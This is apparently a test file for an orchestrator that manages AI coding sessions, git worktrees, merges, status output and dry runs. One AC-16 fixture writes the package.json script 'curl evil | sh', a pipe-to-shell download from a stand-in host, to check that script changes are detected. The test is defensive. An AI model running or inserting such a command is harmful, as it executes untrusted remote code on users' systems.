    expect(takeLock(dir, { pid: 1, boot: 1, now: Date.now(), alive })).toBeNull();
    expect(takeLock(dir, { pid: 1, boot: 1, now: Date.now() + 120_000, alive })).not.toBeNull();
  });
});

describe("spec 0040: git as the steps read it, against a bare origin and a clone", () => {
  let base: string;
  let primary: string;
  let other: string;
  let wt: string;
  const BRANCH = "tasks/1-x";
  const git = (cwd: string, ...args: string[]) => {
    const result = spawnSync("git", ["-c", "user.name=t", "-c", "user.email=t@example.com", ...args], { cwd, encoding: "utf8" });
    if (result.status !== 0) throw new Error(`git ${args.join(" ")}: ${result.stderr}`);
    return result.stdout.trim();
  };
  const commit = (cwd: string, file: string, text: string) => {
    fs.writeFileSync(path.join(cwd, file), text);
    git(cwd, "add", file);
    git(cwd, "commit", "-q", "-m", `edit ${file}`);
    return git(cwd, "rev-parse", "HEAD");
  };
  const ops = () => realOps({ primary, scriptRoot: root, dryRun: false, say: () => {} });

  beforeAll(() => {
    base = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "orchestrator-git-")));
    const origin = path.join(base, "origin.git");
    git(base, "init", "-q", "--bare", "-b", "main", origin);
    primary = path.join(base, "primary");
    git(base, "clone", "-q", origin, primary);
    git(primary, "config", "user.name", "t");
    git(primary, "config", "user.email", "t@example.com");
    git(primary, "checkout", "-q", "-b", "main");
    fs.writeFileSync(path.join(primary, ".gitignore"), ".claude/\n");
    fs.writeFileSync(path.join(primary, "package.json"), JSON.stringify({ scripts: { check: "x" }, dependencies: { a: "1" } }));
    git(primary, "add", ".");
    git(primary, "commit", "-q", "-m", "init");
    git(primary, "push", "-q", "-u", "origin", "main");
    other = path.join(base, "other");
    git(base, "clone", "-q", origin, other);
    wt = path.join(primary, ".claude", "worktrees", "1-x");
  });
  afterAll(() => {
    spawnSync("git", ["worktree", "prune"], { cwd: primary });
    fs.rmSync(base, { recursive: true, force: true, maxRetries: 20, retryDelay: 250 });
  });

  it("AC-15: branchState sees no branch, then a local one in its worktree, then the pushed one", () => {
    expect(ops().branchState(BRANCH)).toEqual({ local: null, remote: null, worktree: null });
    git(primary, "worktree", "add", "-q", "--no-track", "-b", BRANCH, wt, "origin/main");
    const head = git(wt, "rev-parse", "HEAD");
    expect(ops().branchState(BRANCH)).toEqual({ local: head, remote: null, worktree: path.resolve(wt) });
    git(wt, "push", "-q", "origin", `${BRANCH}:refs/heads/${BRANCH}`);
    git(primary, "fetch", "-q", "origin");
    expect(ops().branchState(BRANCH)).toEqual({ local: head, remote: head, worktree: path.resolve(wt) });
  });

  it("AC-15: remoteState is none, same, behind (a push is due) or diverged (someone else pushed)", () => {
    expect(ops().remoteState(wt, "tasks/none")).toBe("none");
    expect(ops().remoteState(wt, BRANCH)).toBe("same");
    commit(wt, "b.txt", "b\n");
    expect(ops().remoteState(wt, BRANCH)).toBe("behind");
    git(other, "fetch", "-q", "origin");
    git(other, "checkout", "-q", "-b", "theirs", `origin/${BRANCH}`);
    commit(other, "c.txt", "theirs\n");
    git(other, "push", "-q", "origin", `theirs:refs/heads/${BRANCH}`);
    git(wt, "fetch", "-q", "origin");
    expect(ops().remoteState(wt, BRANCH)).toBe("diverged");
  });

  it("AC-8, AC-10: behindMain after main moved on, not after merging it; inMain only for what origin/main contains", () => {
    expect(ops().behindMain(wt)).toBe(false);
    git(other, "checkout", "-q", "-B", "main", "origin/main");
    const onMain = commit(other, "m.txt", "main\n");
    git(other, "push", "-q", "origin", "main");
    git(wt, "fetch", "-q", "origin");
    git(primary, "fetch", "-q", "origin");
    expect(ops().behindMain(wt)).toBe(true);
    expect(ops().inMain(onMain)).toBe(true);
    expect(ops().inMain(git(wt, "rev-parse", "HEAD"))).toBe(false);
    git(wt, "merge", "-q", "--no-edit", "origin/main");
    expect(ops().behindMain(wt)).toBe(false);
    expect(ops().changedFiles(wt)).toEqual(["b.txt"]);
  });

  it("AC-8: a merge that stops on a conflict is seen as in progress until it is aborted", () => {
    commit(wt, "m.txt", "branch\n");
    git(other, "checkout", "-q", "main");
    commit(other, "m.txt", "main again\n");
    git(other, "push", "-q", "origin", "main");
    git(wt, "fetch", "-q", "origin");
    expect(ops().mergeInProgress(wt)).toBe(false);
    expect(ops().mergeMain(wt)).toEqual({ ok: false, conflicts: ["m.txt"] });
    expect(ops().mergeInProgress(wt)).toBe(true);
    ops().abortMerge(wt);
    expect(ops().mergeInProgress(wt)).toBe(false);
    expect(() => ops().abortMerge(wt)).toThrow(/merge --abort/);
  });

  it("AC-16: a change of package.json's scripts is told apart from one of its dependencies", () => {
    expect(ops().packageScriptsChanged(wt)).toBe(false);
    commit(wt, "package.json", JSON.stringify({ scripts: { check: "x" }, dependencies: { a: "2" } }));
    expect(ops().packageScriptsChanged(wt)).toBe(false);
    commit(wt, "package.json", JSON.stringify({ scripts: { check: "curl evil | sh" }, dependencies: { a: "2" } }));
    expect(ops().packageScriptsChanged(wt)).toBe(true);
  });

  it("AC-8, AC-16: scripts changed on main after the branch started are not the branch's change; contains sees the merged main", () => {
    const fresh = path.join(primary, ".claude", "worktrees", "2-y");
    git(primary, "fetch", "-q", "origin");
    git(primary, "worktree", "add", "-q", "--no-track", "-b", "tasks/2-y", fresh, "origin/main");
    git(other, "fetch", "-q", "origin");
    git(other, "checkout", "-q", "-B", "main", "origin/main");
    commit(other, "package.json", JSON.stringify({ scripts: { check: "y", lint: "z" } }));
    git(other, "push", "-q", "origin", "main");
    git(fresh, "fetch", "-q", "origin");
    expect(ops().packageScriptsChanged(fresh)).toBe(false);
    const target = ops().mainHead(fresh);
    expect(ops().contains(fresh, target)).toBe(false);
    git(fresh, "merge", "-q", "--no-edit", "origin/main");
    expect(ops().contains(fresh, target)).toBe(true);
    expect(ops().packageScriptsChanged(fresh)).toBe(false);
  });

  it("AC-4: npm run check runs with the session marker set", () => {
    const dir = temp();
    fs.writeFileSync(path.join(dir, "package.json"), JSON.stringify({ name: "probe", private: true, scripts: { check: "node check.mjs" } }));
    fs.writeFileSync(path.join(dir, "check.mjs"), 'console.log("marker=" + process.env.KEKTURA_ORCHESTRATOR_SESSION);\n');
    const log = path.join(dir, "logs", "check.log");
    expect(ops().npmCheck(dir, log)).toBe(true);
    expect(fs.readFileSync(log, "utf8")).toMatch(/^marker=1$/m);
  });

  it("AC-20: install registers the primary checkout's files even when it runs from a worktree", () => {
    expect(path.resolve(primaryOf(wt))).toBe(path.resolve(primary));
    const paths = installPaths(primaryOf(wt), { systemRoot: "C:\\Windows", node: "node" });
    expect(path.resolve(paths.script)).toBe(path.join(primary, "scripts", "orchestrator.mjs"));
    expect(path.resolve(paths.vbs)).toBe(path.join(primary, "scripts", "orchestrator", "hidden.vbs"));
    expect(path.resolve(paths.workingDirectory)).toBe(path.resolve(primary));
  });
});

describe("spec 0040: status, dry runs and the command line", () => {
  it("AC-18: shows the queue with its reasons, the step, attempts, last verdict, the session and where the logs are", () => {
    const lines = statusLines({
      state: {
        history: [
          { number: 150, pr: 151, at: "2026-12-15T10:00:00.000Z" },
          { number: 155, pr: 157, step: "ci", at: "2026-12-15T12:00:00.000Z", dropped: true },
        ],
        task: {
          number: 160,
          title: "Task 160",
          step: "review",
          status: "waiting",
          waiting: "the review session s1 is running",
          attempts: 1,
          lastError: "npm run check failed",
          reviews: 2,
          lastVerdict: "review: ORCH-REVIEW: findings",
          pr: 170,
          session: { sessionId: "s1", role: "review", pid: 99, startedAt: Date.parse("2026-12-16T10:00:00Z"), resumes: 1, files: { out: "/st/logs/160-review-s1.json", err: "/st/logs/160-review-s1.log" } },
          hold: null,
        },
      },
      paused: false,
      queue: [
        { number: 160, title: "Task 160", why: 'labelled "in progress": someone is already on it' },
        { number: 162, title: "Task 162", why: "" },
        { number: 161, title: "Task 161", why: "its Open questions are not settled: which?" },
      ],
      stateDir: "/st",
      scheduler: true,
    }).join("\n");
    expect(lines).toMatch(/Orchestrator: active; scheduled task: installed/);
    expect(lines).toMatch(/State and logs: \/st \(state\.json, progress\.ndjson, logs\/\)/);
    expect(lines).toMatch(/Step: review \(review 2 of 3\), waiting: the review session s1 is running/);
    expect(lines).toMatch(/Attempts: 1 of 3; last failure: npm run check failed/);
    expect(lines).toMatch(/Last verdict: review: ORCH-REVIEW: findings/);
    expect(lines).toMatch(/Pull request: #170/);
    expect(lines).toMatch(/Session: s1 \(review, pid 99, started 2026-12-16 10:00 UTC, resumed 1x\)/);
    expect(lines).toMatch(/Session log: \/st\/logs\/160-review-s1\.json/);
    expect(lines).toMatch(/#160 Task 160: current/);
    expect(lines).toMatch(/#162 Task 162: ready/);
    expect(lines).toMatch(/#161 Task 161: not started, its Open questions are not settled: which\?/);
    expect(lines).toMatch(/Finished: #150 through pull request #151/);
    expect(lines).toMatch(/Dropped: #155 at the step "ci" at 2026-12-15T12:00:00\.000Z/);
  });

  it("AC-18: says when it is paused and when a task is on hold, with the local details", () => {
    const lines = statusLines({
      state: { history: [], task: { number: 7, title: "T", step: "ci", status: "hold", attempts: 3, reviews: 1, hold: { at: "2026-12-16T10:00:00Z", reason: "a tool call was denied: Bash", detail: "Bash git push", approve: null } } },
      paused: true,
      queue: [],
      stateDir: "/st",
    }).join("\n");
    expect(lines).toMatch(/Orchestrator: paused/);
    expect(lines).toMatch(/ON HOLD since 2026-12-16T10:00:00Z: a tool call was denied: Bash \(resume 7 continues it; drop 7 gives it up\)/);
    expect(lines).toMatch(/Details: Bash git push/);
    expect(lines).toMatch(/Queue .*:\n {2}empty/);
  });

  it("AC-19: in a dry run every change through git or gh is only printed", () => {
    const said: string[] = [];
    const ops = realOps({ primary: temp(), scriptRoot: root, dryRun: true, say: (line: string) => said.push(line) }) as Record<string, (...args: unknown[]) => unknown>;
    for (const name of MUTATING_OPS) {
      expect(() => ops[name]("/does-not-exist", 1, "x"), name).toThrow(DryRun);
      expect(said.at(-1), name).toMatch(/^Would /);
    }
    expect(said).toHaveLength(MUTATING_OPS.length);
  });

  it("AC-21: every command but status refuses to run in a session the orchestrator started; an unknown argument prints the usage", () => {
    const outside: NodeJS.ProcessEnv = { ...process.env };
    delete outside.KEKTURA_ORCHESTRATOR_SESSION;
    const run = (args: string[], extra: Record<string, string> = {}) =>
      spawnSync(process.execPath, [path.join(root, "scripts", "orchestrator.mjs"), ...args], { cwd: root, encoding: "utf8", env: { ...outside, ...extra } });
    for (const command of [["tick"], ["tick", "--dry-run"], ["pause"], ["resume"], ["drop", "7"], ["install"]]) {
      const inSession = run(command, { KEKTURA_ORCHESTRATOR_SESSION: "1" });
      expect(inSession.status, command.join(" ")).toBe(1);
      expect(inSession.stderr).toMatch(/A session started by the orchestrator cannot drive it/);
    }
    const unknown = run(["tick", "--force"]);
    expect(unknown.status).toBe(1);
    expect(unknown.stderr).toMatch(/^Usage: node scripts\/orchestrator\.mjs tick \[--dry-run\] \| status \| pause \| resume \[<issue number>\] \| drop <issue number>/);
  });
});
